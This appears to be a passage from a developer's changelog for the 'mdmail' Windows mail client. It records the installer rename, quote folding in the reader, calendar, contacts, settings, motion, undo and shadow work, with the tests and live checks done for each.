- Installer: AppName/exe/setup mdmail (mdmail-Setup-<v>.exe), DefaultDirName {localappdata}\Programs\mdmail. Inno reuses the previous install folder for the same AppId, so an existing install stays in Programs\Barbican; new installs go to Programs\mdmail. It asks a running mdmail.exe or barbican.exe to quit (events Local\mdmail.Quit.<pid> / Local\Barbican.Quit.<pid>), deletes barbican.exe and the Barbican shortcuts, and removes Barbican's Run value, mailto keys and AUMID after installing. hub.txt waits for mdmail.exe and barbican.exe. Hub catalogue change: briefs/hub-mdmail.md (coordinator's briefs folder).
- Identity: "Letter Pocket" kit. ui/mdmail.svg (master, 64-unit) and ui/mdmail-16.svg (16 px drawing, used for icon sizes up to 20 px); packaging/icons regenerated with tools/make-icons.ps1. Unread badge stays amber with a white ring (3.3:1 against the brown tile).
- Colours: light accent #af553b (white text 5.02:1; ink on page 4.85, bar 4.60, pane 4.52, popup 4.89, field 5.02), dark accent #dc7b53 (black text 7.0:1; ink on page 5.43, bar 4.85, pane 5.05, popup 4.66, field 5.62; the kit's #ffb397 read as peach). Derived: on light #e8dad6 / dark #593e33, selection light #c27f6b / dark #87523c (text 5.37 / 5.1). Hover and pressed come from the toolkit's mix (10% / 20% of the popup), not the kit's #b55c47 / #a65034; the toolkit has no knob for them.
- Not done: the titlebar/sign-in mark is still the mail glyph in the accent (app and mockups agree); swapping it for the Letter Pocket mark needs a toolkit image in the title bar and new mockup probes. ROADMAP.md, spec/parity.csv and historical notes still say Barbican.

## v26-listbar: the mailing-list banner is a header link

- The idle list banner is gone. A quiet muted "Unsubscribe" link sits after the sender address in the reader header (accent on hover, tooltip names the method). Click: the confirm banner (unchanged), then a toast "Unsubscribed from <sender>." (no Undo: an unsubscribe cannot be taken back). Dismiss is gone; Failed keeps its banner with Dismiss.
- New mock `mail-reader-list` with probes (dark, light); `MDMAIL_DEMO=mockups` row 2 (The Example Digest) now carries List-Unsubscribe, and the demo invitation no longer attaches to that row in the mockup set.
- Open: every toolkit Info bar draws its border in the palette accent (terracotta, red-ish) on a fixed blue fill (`severity_colors_in` in mdshared-ui infobar.rs): the read receipt and invitation banners still look like the old red-on-blue. A toolkit fix (accent-derived or blue Info ink), not an mdmail one-liner. Not verified: the hover colour and tooltip by eye (pointer cannot be driven in the background).

### v27-reader (2026-12-01)

Done (src/ui/reader_pane.rs, window/reading.rs): quoted history of received mail folds behind a "•••" pill. Text bodies: `fold_text` (On ... wrote: with "> " lines, wrapped attributions, -----Original Message-----, Outlook "From/Sent/To/Subject" block with its underscore rule) cuts the body at the quote; `Part::Quote` toggles (`Reader::toggle_quote`), the open quote keeps the bar and muted style. HTML bodies: `fold_html` wraps gmail_quote, blockquote type=cite (+ attribution div above) and Outlook divRplyFwdMsg (+ preceding hr, to the end) in a `<details>` with a "•••" summary (no script, so the CSP does not matter). Forwards and messages with nothing before the quote are not folded. Detection reuses `rte::html::is_attribution`. Tests: 4 new in reader_pane.

Wired: `shown_body` (src/main.rs) calls `fold_html`; `fold_html` also folds Outlook's bold From/Sent/To/Subject block. The pill reads "•••  Show quoted text" (mock-thread). Demo: row 8 of the mockups demo has the mock's two paragraphs and a quote; the banners demo's row 0 is a Gmail-quote HTML body. Probes: mail-thread-quote (folded), mail-thread-quote-open (`quote` automation command presses the pill), mail-3pane now presses the pill first (its quote rail is open in the mock). Shots: review\img27-reader (html-quote-folded-app.png is the real WebView2 page).
Not verified in the app: clicking the HTML toggle (no automation reaches the webview; the page's ResizeObserver on the body, mailview.rs, re-measures on any size change, and `summary` is a native focusable element: Tab, Enter, Space). Search: mail-search-suggestions 1/1 and mail-search-filters 4/4 pass.
Checked by reading only: the invitation banner is built (reader.rs `Invite`, reading.rs Accept / Maybe / Decline; `cal-invite` is the calendar popover mock, not the reader). searching.rs already draws the suggestions dropdown and the Filters panel (the v24 "not built" note above is stale); probes mail-search-* were not run. List: the verification code chip exists (`otp::find`, list.rs); a "Copy code" button and a hover tag picker are in no mockup, so not built.
## v27-cal: the Calendar screen on the toolkit (2026-12-01)

Built: `src/ui/calendar_page.rs` (page: sidebar with mini month and calendar list, head, day/week time grid, month, agenda, tasks with a task panel (editing: see Round 2), details panel, scope and delete dialogs, drag to move, title-row search filter), `src/ui/calendar_editor.rs` (event editor dialog on `cal_editor::Form`: toolkit `datepicker`, toggle, `TextArea` for the notes, guests as chips, "Send invitations" checkbox), `src/ui/window/calendar_view.rs` (glue: load via `calendar::fetch_all`, expand via `calendar::expand`, writes through `writeq` and `cal_editor::{create,update,save_scoped,delete_scoped}`, the `cal ...` automation command), `src/ui/demo_cal.rs` (demo data on the mockups' November 2026; frozen clock 10:42 in `MDMAIL_DEMO=mockups`). window.rs has only dispatch hooks (rail, Fid::Calendar, draw, event, `cal` command, reset, search label).

Probes: `docs/mockups/probes/cal-{week,month,day,agenda,tasks,event-editor}[-dark].toml`, geometry probes from the mockups (head, column and hour lines, today circle, details and task panel edges, editor card edges, Save button). All 12 pass; composites in `review\img27-cal\`. The cal probes set `demo = "mockups"` themselves.

Live on the local Stalwart (alice, `http://localhost:18090`; `127.0.0.1` is refused by the apiUrl check): plain event create/edit/move/delete, and a weekly series with edit this / this and following / all and delete this / this and following / all; the server state was read back after each step and matched (override on one date; truncated rule plus a new series; whole series changed; excluded date; until on the rule; gone). The server was left with no events.

Finding (calendar.rs, livesync.rs): this Stalwart leaves `recurrenceRules` out of a `CalendarEvent/get` that names its properties, so every repeating event showed once. `fetch_all` and the live-sync read now ask for all properties (no `properties`). 
Round 2 (merged origin/main with contacts; this section replaces the old "left" list for these items):
- Task panel (`src/ui/task_panel.rs`, edits `cal_extra::TaskForm`, writes `cal_extra::task_patch` = only changed fields): title, Completed, due date and optional time, priority (Low/Normal/High, click again clears), list, repeat (Never..Yearly; a custom rule stays untouched unless "Never"/a preset is picked), steps (tick, add, remove), notes, delete (confirm). Choices write at once; title, a step and notes write when left (Enter, another press, close). Steps are stored as a `checklist` array of {title, done} on the task: Stalwart keeps it (read back live), but I could not check what Bulwark names this, so other clients will not see steps.
- "Task lists" group in the Tasks sidebar (own calendars, or only those flagged `_tasks` in the demo) with open counts; a click narrows the view and its title to that list, click again lifts it.
- Event editor times: an event in another zone is shown on its own zone's clock with the zone name and "Your time" beside it (`cal_editor::your_time`); saving keeps the zone.
- Event editor: custom repeat dialog (every N days/weeks/months/years, weekdays, day of month or nth weekday, ends never/on a date/after N), guests as the toolkit `TokenField` (chips inside the frame, wrapping), suggestions from contacts, groups and recent recipients (`recipients::suggest`, the composer's sources). Fixed: a list open over the notes (suggestions, dropdowns) no longer lets the notes take the press.
- Not built, on purpose: time zone picker (the mockup says it is cut) and "Add video call" (the mockup draws the button but nothing says which link it adds; it would do nothing).
- Invites: Stalwart drops `recurrenceRules` from a get that names properties, so `invite::stored_all` (cancel, counter proposals) saw repeating events as single ones, and so did `reminders::fetch_events` (a repeating event never rang). Both now read all properties; `EVENT_PROPS` is gone. Tests: `stored_request` names no properties.
- Live (local Stalwart, alice, JSON as the app sends it): a task patch with title, notes, due+zone, priority, progress, recurrenceRules, checklist and calendarIds read back whole; null cleared checklist, rule, due and notes; alice left with 0 events. The app itself could not sign in on the throwaway profile (no stored login), so the live path of the GUI was not driven; the demo path was.
- Mouse in the background demo window (new automation commands `down X Y` / `up X Y` beside `hover`/`click`): drag-move of an event (Tue 18:00 to Fri 12:30, snapped), guest typing and suggestion picking, chip chips, repeat menu to Custom dialog (weekday toggle, Ends menu, Done) and saving a custom series; Tasks panel: row open, step tick, priority, Add a step + Enter. Automation: `cal tp state|title|notes|prio|done|repeat|step|tick|unstep|list|due`, `cal tasklist NAME`.
- Toolkit asks: caret positioning on press in `FramedField`/`TokenField` text (the press only focuses); Tab order/a11y for dropdown buttons; a datepicker whose time can be added by a click (the panel uses an "Add a time" link).
- Search on this screen filters the events and tasks shown by title and place (no server search).
- mockshot only picks the mockups data set for `mail-*` screens.

## v27-compose: inline reply, priority, @mentions

- Inline reply: `Composer.inline` (an `InlineHead`) makes the same composer draw in the reader's rect under a compact header, as a card (`composer::draw` wraps `draw_form`). Opened from `compose_answer` when `compose::should_dock(replyUnderMessage)` and the pane is on and no message is open over the list. Window hooks (outside the brief's files, minimal): `list_shown`, the splitter and `draw_composer`'s area in window.rs (`comp_area`, `comp_full`). Nothing in reader_pane.rs or reading.rs. Pop out = `Composer::pop_out`.
- While an inline reply is open a press in the list is refused with "Send or close the reply first." (no silent draft save, no second composer). Open: switching messages with the list keys is not guarded beyond that.
- Priority (G-077): `Outgoing.priority` (jmap.rs, one field and the two headers). Footer flag cycles Normal, High, Low. Not done: restoring the priority of a re-opened draft, and classification labels.
- @mentions (G-075): logic in compose.rs (port of recipient-mentions.ts), list over the body. Body is plain text, so the sent text has "@Name" but no mailto link or chip. Not done: mentions of the directory.
- G-079 (link to a file from Files) skipped: no share-link API in the code. Owner 2026-12-02: public links are cut, so G-079 is won't-do.
- Probe compose-inline passes (665 vs 666). Shots: barbican-wt/review/img/v27-compose. Not verified by eye: light theme, hover and the @ list in the running app.

## v27-contacts: Contacts screen, Files sidebar keys

- Built: `src/ui/contacts_page.rs` (+ `contacts_page/editor.rs`) and `src/ui/window/contacts_view.rs`. Sidebar (books,
  groups, categories, Duplicates, Import vCard), list with letters and search, detail, group page (add with suggestions,
  remove, Email the group, rename, delete), duplicates and merge, vCard import (summary bar) and export, editor
  (names, company, typed email/phone/address/date/website/related rows, notes, photo, book, groups), delete with confirm,
  "Email" through `compose_new`. Demo data for the demo and `MDMAIL_DEMO=mockups`. Automation: `contacts open|state|side|rows|openside N|select N|edit|new|set N TEXT|add S|save|cancel|delete|confirm|search T|merge|write|export`.
- window.rs touches: `mod`, `Fid::{FilesSide,Contacts,ContactsSide}`, field + init, reset, rail dispatch, draw, side draw, event, focus groups (3 lines), automation line. reading.rs: `Pick::Contact(u32)`.
- Favourites: keyword `$favorite` on the card (Bulwark has no favourite contacts; kept out of the categories), star in the detail header and list rows, a "Favourites" sidebar row with its count (`kw` filter `fav`).
- Recent mail card: Email/query (OR of from/to per address, newest first, 5) + Email/get, off the UI thread; "Show all" opens Mail searched for the first address. Demo shows two fixed rows for Ada.
- Header chips: address book (outline), categories, groups. Detail avatar uses the same `Colours::tile(name)` as the list, so a person has one colour; the palette's pick for "Ada Fernwood" is dark, the mock's t1 is blue (not changed).
- Left out on purpose: "Schedule" (Calendar is not built) and "Directory" (the principals directory is not wired to the sidebar).
- Checked: full `cargo test` passes; `live_contact_round_trip` (ignored; local Stalwart, alice) created, edited, grouped, exported and deleted a contact and left alice at 3 cards; mockshot contacts-list-detail 3/3 on the debug exe. Editor and group probes were written but not run.
- Files sidebar: a stop `Fid::FilesSide` (Tab/F6), arrows, Home/End, Enter/Space, Right/Left fold the tree; ring drawn by the page.

## v27-motion: motion, real skeletons, list preload

- `ui/fx.rs` + `window/motion.rs`: region cross-fades on the toolkit's `PageTransition` (view/layout 170 ms, list 140, reader 130, popups 120, hover 90, ease-out), found by comparing frame keys at the start of a frame; tab underline glides (`anim.value`). Reduce motion (setting or Windows) begins nothing; idle window draws nothing.
- `ui/skeleton.rs`: `row_geo` is shared by `list::draw_row` and the skeleton, so bars sit on the real lines in all four densities; "Today" heading; pulse; shown after 150 ms (`SHOW_AFTER`); Contacts and Files skeletons; no "Loading" words where a skeleton shows. Calendar and Settings are not covered (other lanes).
- `listcache.rs` + `window/preload.rs`: first pages LRU (24 entries, 6 MB), startup prefetch (Inbox, unread, pinned, max 6), hover prefetch (80 ms), left list stored, cached page shown at once and refreshed behind. Reader neighbours already prefetched by `msgload`. `MDMAIL_DEMO_LATENCY_MS` slows the demo for shots; automation `cache` reports the list cache.
- Toolkit asks: a way to take a snapshot of a region from event code (now the start of draw), and a per-row insert/remove slide (now cross-fade).
- Review fixes: no popup fade over an HTML message (the page is WebView2's, not in the bitmap); a refresh behind a cached page is dropped only when rows were paged in, and skipped after a local action; prefetch uses the All-tab filter and the UI thread's unread-first size; the cache has an epoch so a fetch begun before sign-out cannot refill it; the skeleton heading follows unread-first; the Files picker has its skeleton.
- Review fixes 2: the composer's Files picker and the Files grid draw their own skeletons (picker rows with the real column positions, grid tiles at tile geometry); hover fades outside the content (tree rows, rail, title buttons) now finish in `motion_hover` every frame; a scroll cancels the running list and hover blends; hover prefetch relies on LRU eviction instead of switching itself off when the cache is full; `mail.rs` tests for the cached page and its refresh (`list_refreshed`, `note_cached_shown`, `first_page_snapshot`). With `MDMAIL_DEMO_LATENCY_MS` a demo message not opened before also arrives after the delay (a real reader skeleton for the shots).
- Evidence (review/img/v27-motion/final): skeleton, loaded and 50% overlay per screen (mail list x4 densities x light/dark, reader, Contacts, Files table, grid and picker), frame strips of folder switch, view switch, reader open, menu, toast, archive and inline reply, idle CPU 0.0% still, skeleton pulse about 18% of a core. Known (open items fixed in round 3, see below): between the old list fading out and the skeleton (first 150 ms) the list is blank; the skeleton has only the first day heading, so rows after a later heading sit lower in the loaded list; the forced `state loading` reader skeleton is the mockup's, a real load draws the real header with body bars.

Round 3 (owner: loading must not be janky, skeleton lines must align):
- Folder switch: a list that showed rows a moment ago gets its skeleton at once, under the cross-fade (no `SHOW_AFTER` wait), so no blank frame; only the first load of an empty list waits 150 ms. View switches fade the whole body from the old pixels, so they have no blank.
- Skeleton shape: `Fx.shapes` keeps the groups (heading, row count) of each folder's list as last shown (key: folder and tab); the skeleton lays out those headings and rows as `MessageList` does. With no known page, `mail::default_shape` guesses from the grouping rule (Today, Yesterday, weekdays/months; unread-first: Unread, Everything else). Overlays in `review/img/v27-motion/final/mail-list-*` now match at 3 headings.
- Pulse: sampled every 50 ms (`skeleton::PULSE_MS`) and asked for as a wake-up (`Animator::wake_at`), not as a continuous animation; the damage is the skeleton's rect. Skeleton CPU: about 13-18% of a core before, 0.0-0.2% now (20 s windows, demo profile, background window).
- The reader's scroll offset is in `Keys` (`reader_scroll`); the same message scrolling cancels the reader blend.
- Focus: nothing in this branch shows, activates or foregrounds a window (diff against origin/main has no `focus_window`, `show_window`, `restore`, `set_maximized`, WebView calls); the only paths are the existing `show_main` (`focus_window` skipped in a background window) and `restore_window` (maximize skipped). The one earlier "came to the front" report is not reproducible from the code.
- Archive row removal is a layout animation (replaces the cross-fade; no toolkit ask needed): `motion::removal_gaps` finds rows taken out of the list (same rows minus some), each run becomes a gap of `row_h` per row above the row that follows it (none above the top of the view or at the end), `MessageList::set_gaps` adds the gap as height on that row's entry and draws/hit-tests the row below it (`row_box`), and `anim.value("row-gap")` closes it with `fluent::MOVE`, so the rows below slide up and nothing ghosts. No snapshot blend begins for that change; a second removal keeps the open gap (`merge_gaps`); reduced motion removes the rows at once.
- Skeleton shape key = list, date groups setting, unread-first and the day (`shape_key_of`), so a changed grouping setting or a new day never reuses an old shape.
- Last rounds: a rapid second removal carries a dropped gap's remaining px to the next surviving row (`merge_gaps`); a removal that moved the scroll (list at the bottom) falls back to the list cross-fade. Calendar: view switch (Day/Week/Month/Agenda/Tasks) cross-fades the content, the event editor and its questions open with the shared popup fade, and a loading calendar shows a skeleton in the real layout of the current view (`Page::draw_loading`, behind `SHOW_AFTER`); reduced motion skips all of it. Palette, shortcuts sheet, notification centre and account switcher already use the popup blend. Skeleton not seen in a shot (the demo loads synchronously).
- Sticky heading over a gap: `list::sticky_at` picks the group whose in-flow heading (after its gap) is above the top, so a gap belongs to the group that lost the row and its heading stays drawn through the hand-over; it is drawn at the base heading height and pushed up from the next heading's in-flow top, not its slot's. `MessageList::hit` uses the same sticky box, so drawing and hit-testing agree.
- Review fixes (merge with v27-motion-set): the theme blend covers the content only (the frosted title row, rail and side pane change their Mica key with the theme, so they follow the backdrop's own switch); the Settings nav glide is instant in high contrast; in the side layout the page slots ignore the nav list's scroll (it reveals the chosen page while it opens). A heading that went with its rows (the only row of its day archived) stays drawn as the sticky heading until its gap has closed (`MessageList::set_ghosts`, `removal_plan`), instead of the group above showing for the gap.

## v27-motion-set: motion in Settings and the pages' content (v27-motion-set, 2026-12-01)

- `window/motion_settings.rs` (own file, so `motion.rs`/`list.rs` stay free for the list-removal work): `SettingsFx` with `Slot`s on the shared constants (page cross-fade `LIST_MS`, dropdown `POPUP_MS`, theme `VIEW_MS`), begun at the start of the frame like the others and finished after the content / at the end.
- Settings: opening and closing use the existing view fade; choosing a page cross-fades the content pane and the list's selection fill and accent bar glide (`anim.value`, `fluent::MOVE`, held in list space so scrolling is no motion); toggles, segments, hover fills, scrollbar and the open menu's rows come from the toolkit's `Form::draw_animated` (knob slide plus track colour, segment thumb slide); nav hover fades (`document::HOVER`); the status line enters and leaves with `anim::pop` over `fluent::ENTER`/`EXIT`; a theme change cross-fades the content; the title row, rail and side pane follow the backdrop's own switch. Dropdown menu fade: the form keeps its menu private, so `Page::dropdown_open` follows the presses and keys that open and close it and the page body cross-fades (fade only, no scale).
- Other screens: Contacts (selected contact, editor), Files (folder, grid/table, details) and the Calendar (date) cross-fade the content when that changes; a load keeps its skeleton gate. Audit of the rest in the report.
- Idle CPU in Settings: 0.0% over 10 s still, with a dropdown open and hovering the list. Reduce motion (setting On) begins nothing: frame strips equal the final frame.
- Toolkit asks: `Form::menu_rect()` (so the menu can use the shared pop with scale), animated inline hints/validation inside the form, animated group expand/collapse (the form has none).

## v27-settings Settings complete and real (v27-settings, 2026-12-01)

- Audit: a test (`settings_wiring_tests`) lists every settings row with a key and fails when no code reads the key; another fails for a button row `settings_button` does not handle. Rows with no desktop meaning are listed with a reason in `settings::NOT_APPLICABLE` and not shown: showOnboardingOnNewDevices, uiStyle, keepAppsLoaded, swipeRight/LeftAction, listColumns, messageListOrderScope, sidebarAccountSwitcher (same as sidebarAccountHead), showRailAccountList, showSharedMailAccounts, compactSharedMailboxes, rtlEditingSupport, composePlacement, proInterface, proofreading, debugMode, and the hover-action section (no hover buttons in the list yet).
- Wired: dateLocale (`settings::date_pattern`, list, reader, thread, Files; timeFormat now also in the reader), showTagChips, searchDefaultScope (`search_filter` in main.rs), clearSearchOnFolderChange (off keeps the search and runs it in the folder opened), showToolbarLabels, quickReplyEnabled (`rp::Look`), mailAttachmentAction. Buttons that said "not built yet": contacts.import/export (open Contacts, then the vCard flow), mailapp.register/unregister, desktop.update.check/download/restart (restart installs now and quits (the helper waits for the exit)). Live: list-row keys rebuild the rows, the sidebar keys rebuild the tree, the unread badge keys set the title and badge, sidebarAccountHead shows the head.
- Themes (`ui/metrics.rs`): `theme` is system, light, dark, warm, cool (the toolkit's schemes; warm and cool are light); `accent` is theme, system, a swatch `#rrggbb` or custom (+ `accentCustom`); `cornerRadius` (0 to 16, scales rows, buttons and cards from the mockups' 8) and `menuShadow` (none, soft, normal, strong) shape the menus' toolkit look. `Colours::resolve`, `themed` and `accent_of` make the palette; `set_theme` replaces it live and the open reader page is redrawn when dark flips or the light page colour changes. New keys are in settings_sync EXTRA (the sync key is unchanged). Automation: `theme warm|cool`, `accent theme|system|#rrggbb|custom #rrggbb`.
- No dashboard page: no mockup has one, and settings-shell says language, time zone, Sharing and Add-ons are cut. The other Bulwark sections (security, vacation audience and forward, files, contacts import) already exist.
- Probes: skin-warm, skin-cool (page and pane colours of the theme against the mockups' skin tokens), settings-appearance light, dark and settings-shell still pass. Screenshots: `../review/img/v27-settings/`.
- Left: the accent swatches, corner radius and shadow as the mockup's swatch and slider rows (the toolkit's form has choice rows only: ask for a swatch row and a slider row); menus joined to their control and the motion speed (Settings > Accessibility > Reduce motion has the on/off); the shadow strength applies to menus only (cards and dialogs draw the toolkit's fixed shadow); list columns, hover buttons in rows, Compose on the rail or floating, rail account list; the sidebar's Shared mailboxes.
## v27-shell: palette, shortcuts sheet, account switcher, notification centre

- Command palette (Ctrl+K): hosts the toolkit's `mdshared_ui::palette::Palette` (old pointer route); entries come from `palette::commands`, `mail::folder_rows` and `contacts::cards`; `window/overlays.rs`.
- Shortcuts sheet (?): `shortcuts::help_rows` is trimmed to real bindings and a unit test (`every_help_key_is_a_real_binding`) ties each row to `resolve` or a named allowlist, so the sheet and the key handler cannot drift. j/k, o, c, Ctrl+1..4 and Ctrl+N (Mail only) added.
- Account switcher: switch (`switch_worker` over `restore_connect(switching)`; a failure keeps the session), Add account (`app::add_account`, Esc returns), Manage accounts (Settings Account tab). Live switching is not exercised against the local Stalwart yet.
- Notification centre (`window/centre.rs`): `notices::Center` gained kind and target; new mail, reminders and missed reminders are recorded; bell dot; Do not disturb. Demo seeds the mockup's entries in memory only.
- Probes: mail-command-palette, mail-shortcuts, shell-notification-centre (dark pass; light has mock-side bad probes on pixel counts).
- Toolkit asks: the palette's pointer route is deprecated and lacks the query box's edit menu; no neutral segment style (the centre's All/Mail/Calendar/System).
- Not done: confirm dialog for permanent delete, empty/error/loading states beyond the existing ones.

## v28-mailact: undo for mail actions, sidebar menus, drag mail to the sidebar (2026-12-02)

Review findings 1.1, 1.4 (mail part), 1.5 (review/fable/report.md).
- Undo (`src/undo.rs`, `window/undoing.rs`): `actions::run_resolved` captures each message before the change (`mail::listed_rows`: index, mailboxIds, keywords) into `undo::MailUndo`; `act` pushes it on one `undo::Stack` (depth 20, entries older than 10 min dropped, emptied with the session; a selection acted on group by group is one entry). A held send is an `Entry::Send` on the same stack, so Ctrl+Z undoes the newest of either. Undo of a move (archive, delete to Trash, spam, not spam, move): rows back at their index when the list is the same generation (`mail::restore_rows`, first one revealed), counts back (`undo_counts`), and one `Email/set` in the account's write lane (after the action's own) restoring `mailboxIds` plus the keywords the move touched (`$seen` for trash-and-read, `$junk`/`$notjunk`); failure says "Could not undo" and re-reads list and folders. Undo of a mark/tag: the opposite action on only the messages it changed (`undo::keyword_undo`), through the normal path. A failed action write forgets its entry. Not undoable: delete for good (still asked), moves to another account (`moveto:`), phishing reports, notification-button actions.
- Toasts: moves and tags always, marks/stars on more than one message ("3 messages archived", "Message moved to Trash", "2 messages moved to Archive", "Message tagged Work"; glyph per action, Undo link, close button, 8 s); only the newest mail Undo toast stays up, each toast's link undoes its own entry. Keys: Ctrl+Z (outside text fields) and Bulwark's `z`; the shortcuts sheet row is now "Ctrl + Z / z  Undo".
- Sidebar menus (`window/folder_menu.rs`, toolkit `Menu`/popup motion and elevation as the other menus): folder: Mark all as read, New subfolder, Rename (F2), Move to (the Move picker over legal targets, "Top level"), Empty Trash/Spam (confirm, not undoable), Delete folder (confirm; `jmap::delete_folder_tree` sends messages only in the subtree to Trash, keeps the rest, then destroys folders deepest first, `folders::delete_plan`). System folders are not renamed/moved/deleted; views (Starred, unified) have no menu. Folders heading: New folder. Tag: Rename, Colour (palette menu with dots), Delete tag (confirm; keyword stays on messages, Bulwark removeKeyword). Rename and new folder use the toolkit's `rename::Rename` in place (a new folder is a placeholder row, `FolderTree::add_pending`). Folder writes are optimistic locally and go through `writeq::other`, then a full folder reload. The confirm dialog is the toolkit dialog card with Cancel then the action at the bottom right (the review's 4.1/4.2 rule; the calendar's dialogs still have the old order).
- Drag (toolkit `dnd::Drag`): a press on a list row arms it (the whole selection when the row is one of several; that click waits for the release); past 4 px a card with the subject or "N messages" and an accent count badge follows the pointer (85%, 50% with no target); folder/tag rows light up (`dnd::lit` fade + accent bar); drop = `act(move:ID)` (leaving out messages only in that folder already) or `tag:`/`untag:` (untag when all have it), so the undo toast follows; Escape and a lost press cancel. Targets: real folders except the one shown, tags (`dnd::mail_drop_target`/`mail_drop_action`). Not on the folded strip.
- Tests: `undo::tests` (stack order, depth, age, send marker, take/forget, patches, keyword undo, merge, words), `actions::tests` (archive undone back in place and counts; star undo only what changed; delete for good has no undo), `dnd::tests` (drop targets/actions), `folders::tests` (delete plan, folder move rules), `folder_tree::tests` (placeholder row). Full suite 1666 passed.
- Probes: mail-undo-toast(-light) (mock shell-toasts: toast, height, Undo link ink) and mail-folder-menu(-light) (mock mail-context-menu: popup, Delete ink) pass; regression run of shell-toasts(-light), mail-context-menu, mail-tag, mail-move, mail-multiselect, shell-sidebar-expanded(-dark) all pass. Screenshots (light+dark, 15 steps each, mockshot composites): review/img/v28-mailact/. Automation: `undo [list|toast]`, `tree`, `list-rows`, `fask yes|no`, `drag-state`.
- Not verified: against the live Stalwart (demo only: the server writes, folder delete/empty, undo after a reload, shared/unified rows); real pointer drags (driven by automation down/hover/up); IME in the rename field. Known: Ctrl+Z inside a rename field may reach the mail undo if the field does not take it; a new folder appears only after the folder reload (live).
- Toolkit asks: none blocking. Nice to have: a context-menu row with a colour swatch (we paint dots over a ring icon, as the tag flyout does), `dnd::Image` for an app-drawn card (we pass our own rect), and a shadow strength on toasts (still 100%).

### v28-mailact review fixes (Opus review, fix-first)
- Ctrl+Z routing (`undoing::mail_undo_here`, `ctrl_z`): the mail stack only in Mail with the keyboard in the list, list head, reader or tree (or none) and no rename open; in any text field (composer, search, Settings, Calendar, Contacts, rename) only a held send, as before. Routing test `ctrl_z_undoes_mail_only_where_mail_has_the_keyboard`. TOOLKIT ask: undo/redo in `TextField`/`FieldInput` (and `rename::Rename`), so Ctrl+Z in a field undoes the typing; today it does nothing there.
- A selection over several folders captures its rows and generation once, before any group moves. A failed group leaves only its own messages (and nets out its counts) from the undo (`Stack::drop_group`); the entry and toast stay while others remain.
- Delete folder is disabled, and `jmap::delete_folder_tree` refuses, when the folder or one inside it has a role (`folders::subtree_has_role`).
- Undo of a move keeps only folders still loaded (deleted meanwhile: left out, none left: the Inbox; `undo::restore_patch_in`); shared-account rows are sent as they were.
- Rows an undo puts back are kept in the list (the list's `kept` set), so the action's own post-write sync landing after the undo no longer drops them until the next sync (found in the live run; test `rows_an_undo_put_back_survive_a_late_delta`).
- Recheck fix (kept rows): rows an undo puts back are kept only until a sync or reload begun after the undo's write was answered lands (`ListState.syncs` numbers each job, `mail::release_kept_after` notes the count, `release_due` frees them when that job lands); then only the server's list decides, so a later delete or move on another device removes them. A refused undo unkeeps at once (`mail::unkeep`, a row only kept leaves the list) before the reload, so no ghost row; its message names no ids ("Could not undo: It no longer exists."). A row the list already kept on the Unread/Starred tab (opened, read since) stays kept for good after its undo (`MailUndo.kept` from `mail::kept_among` at capture, `mail::undo_written` releases only the others; test `a_row_kept_on_a_tab_stays_kept_after_its_undo`). Tests `an_undone_row_is_released_by_a_sync_begun_after_the_undo_write`, `a_failed_undo_leaves_no_ghost_row`, `a_refused_undo_names_no_ids`. Live (alice, 9/9): undo then syncs keeps the row; undo then a JMAP delete from a script removes the row by push; a message destroyed before Undo gives "Could not undo" and no ghost row, also after F5; counts as before.
- Own gaps: mail drops on the folded strip (the buttons light up); a new folder shows as soon as Mailbox/set answers (inserted from its id, then the full reload); a folder moved into another opens its new parent.
- Live check, local Stalwart as alice (throwaway profile under a scratch APPDATA, settings sync off, Remember me off: no Credential Manager entry; four messages imported, none sent): 30/30 pass, each checked on the server: archive + toast Undo, delete + Ctrl+Z, move + undo, spam + undo ($junk off again), two at once + undo, Ctrl+Z in search leaves the mail alone, new subfolder (in the tree in 0.3 s), rename, move with the picker, drag to a folder + undo, drag to a tag + undo, delete folder with a subfolder (its message to Trash), Empty Trash (alice's own Trash message held aside and put back), Mark all as read, tag rename / colour / delete. Folder counts before and after identical; seeded mail and folders removed; the window never came to the front. Shots: review/img/v28-mailact/live-*.png, 16/17-*-strip-*.png.

## v27-shadows: softer drop shadows

Owner (second round): the first softening went too far; shadows are now about 70% of the ORIGINAL strength (origin/main), in light and dark. All app-drawn shadows go through `src/ui/elevation.rs`: the toolkit's plain stepped shadow (ten boxes, as `Painter::shadow_with`) at a step factor of the old strength (LOW, MID, HIGH, DIALOG, MENU all 1.0; CARD .4 for the inline composer card, which was already .4) with ONE knob, `SHADOW_SCALE = 0.7`, applied as the SHARE OF BOXES drawn (7 of 10, spread evenly) at the old per-box alpha. Scaling the alpha does not work: the toolkit truncates it to a whole /256 and blends with `>> 8`, so 0.7 came out as 50% in light (2/256 -> 1/256, the .4 inline card to 0) and 75-100% in dark. Drawing boxes is linear on any background; a test (`elevation::tests`) renders the shadow at 1.0 and at SHADOW_SCALE on light (233/250/255) and dark (32/40/46) backgrounds and checks the darkness ratio is 0.70 +/- 0.06, and that the light inline card keeps a shadow. Dialogs draw their shadow in `elevation::dialog_card` (twice on dark, as the toolkit does) and the toolkit card with `Some(0.0)`; the window's menu (`Shell.menu`, whichever code opened it) is drawn with the toolkit's shadow off and `elevation::menu` casts it (window.rs). Rev3: single-line field right-click menus (`FieldInput`) are now cast by `elevation::draw_field_menu` (`FieldInput::menu_mut()` -> `Cascade::place_in`, per-menu shadow off + `elevation::menu`), so they are 70% like the window menu; the settings find field's menu is never drawn by the page (existing). Rev4 (after merging settings/shell/cal): TextArea menus (composer body, contact notes) are cast by `elevation::draw_area_menu`: the menu look has the shadow off (`area_menu_look`) and the shadow is cast under `TextArea::edit_menu_bounds()` inset by 20 px and 26 px at the top (the pop margin, the 18 px reach and the 6 px drop; 20 when the menu was flipped above), measured 70% in light and dark. New shadows from the other lanes go through the same tokens: calendar editor/pickers/task panel/popovers and the notification centre use `elevation::mid`, the calendar dialogs `elevation::dialog_card`, the window menu `elevation::menu_at` (scaled by Settings' menu shadow). The command palette is the toolkit's and stays at full strength (toolkit ask: a shadow strength on `Palette`). The settings textarea's and the calendar editor's/task panel's notes menus are not drawn by the app. Automation gained `rclick X Y`. TOOLKIT ask: a menu accessor on `TextArea`. Older note about all right-click menus: still use `Look::shadow_strength = menu_strength()` (0.7), which the toolkit truncates (light about 50%, dark 50-100% by background), and the settings Form's dropdown is the toolkit's own `Menu` kept inside the Form (settings.rs:1152, drawn by `form.draw` -> `menu.draw_in`, no setter for its look): it stays at 100%. Both wait on the toolkit (K-shadow, or rounding/float blending). Mock: `--shadow-scale: .7` in tokens.css and each skin file multiplies the alpha of `--shadow-popup`, `--shadow-dialog` and `--shadow-k` (the soft skin); `--shadow-toast` keeps the old values. To tune, change 